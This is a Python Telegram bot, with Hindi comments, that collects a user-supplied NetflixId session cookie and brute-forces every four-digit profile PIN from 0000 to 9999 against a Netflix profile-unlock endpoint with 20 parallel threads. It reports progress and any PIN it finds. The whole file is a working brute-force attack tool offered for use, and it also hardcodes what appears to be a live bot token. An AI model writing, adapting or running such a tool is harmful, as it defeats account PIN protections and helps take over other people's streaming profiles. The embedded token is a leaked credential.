import os
import time
import requests
import telebot
from concurrent.futures import ThreadPoolExecutor, as_completed

BOT_TOKEN = "8856885362:AAFNMoszFhCKCY78p44NQd91ZiL13cwXbt0"
bot = telebot.TeleBot(BOT_TOKEN)
USER_DATA = {}

# फास्ट ब्रूट-फोर्स (हर पिन चेक करेगा, कोई skip नहीं)
def brute_force_fast(cookie_value, chat_id):
    url = "https://www.netflix.in/api/shakti/v1/profile/unlock"
    headers = {"User-Agent": "Mozilla/5.0"}
    cookies = {"NetflixId": cookie_value}
    
    found_pin = None
    total = 10000
    checked = 0

    def try_pin(pin):
        pin_str = f"{pin:04d}"
        try:
            r = requests.post(url, cookies=cookies, headers=headers, data={"pin": pin_str}, timeout=2)
            if '"success":true' in r.text:
                return pin_str
        except:
            pass
        return None

    with ThreadPoolExecutor(max_workers=20) as executor:
        futures = {executor.submit(try_pin, pin): pin for pin in range(10000)}
        for future in as_completed(futures):
            checked += 1
            result = future.result()
            if result:
                found_pin = result
                executor.shutdown(wait=False)
                break
            # हर 500 पिन पर स्टेटस भेजो (ताकि पता चले कि बॉट चल रहा है)
            if checked % 500 == 0:
                try:
                    bot.send_message(chat_id, f"⏳ Checked {checked}/{total} pins...")
                except:
                    pass

    if found_pin:
        return f"✅ PIN FOUND: {found_pin}\nProfile unlocked!"
    else:
        return "❌ No pin found (0000-9999)."

@bot.message_handler(commands=['start'])
def start_cmd(message):
    USER_DATA["chat_id"] = message.chat.id
    bot.reply_to(message, 
        "🔓 **Netflix Fast Unlock Bot**\n"
        "Send me your NetflixId cookie to start.\n\n"
        "Commands:\n"
        "/bruteforce - Auto brute-force (0000-9999) [FAST]\n"
        "/unlock <pin> - Unlock with known pin\n"
        "/status - Check profile status"
    )

@bot.message_handler(commands=['unlock'])
def unlock_pin(message):
    try:
        _, pin = message.text.split()
        if len(pin) != 4 or not pin.isdigit():
            bot.reply_to(message, "❌ Pin must be 4 digits (e.g. 1234)")
            return
        cookie = USER_DATA.get("cookie")
        if not cookie:
            bot.reply_to(message, "❌ Send your Netflix cookie first.")
            return
        bot.reply_to(message, "⏳ Checking pin...")
        r = requests.post("https://www.netflix.in/api/shakti/v1/profile/unlock",
                          cookies={"NetflixId": cookie},
                          headers={"User-Agent": "Mozilla/5.0"},
                          data={"pin": pin},
                          timeout=5)
        if '"success":true' in r.text:
            bot.reply_to(message, f"✅ Profile unlocked with pin {pin}!")
        else:
            bot.reply_to(message, "❌ Wrong pin or error.")
    except:
        bot.reply_to(message, "❌ Usage: /unlock 1234")

@bot.message_handler(commands=['bruteforce'])
def bruteforce_cmd(message):
    cookie = USER_DATA.get("cookie")
    if not cookie:
        bot.reply_to(message, "❌ Send your Netflix cookie first.")
        return
    bot.reply_to(message, "⏳ Brute-force started (0000-9999) with 20 threads... This will take ~2-4 min.")
    result = brute_force_fast(cookie, message.chat.id)
    bot.reply_to(message, result)

@bot.message_handler(func=lambda m: True)
def handle_cookie(message):
    if "NetflixId" in message.text or "v%3D" in message.text:
        USER_DATA["cookie"] = message.text.strip()
        bot.reply_to(message, "✅ Cookie saved! Use /bruteforce or /unlock <pin>")
    else:
        bot.reply_to(message, "❌ Send a valid NetflixId cookie (starts with v%3D...)")

if __name__ == "__main__":
    bot.infinity_polling()
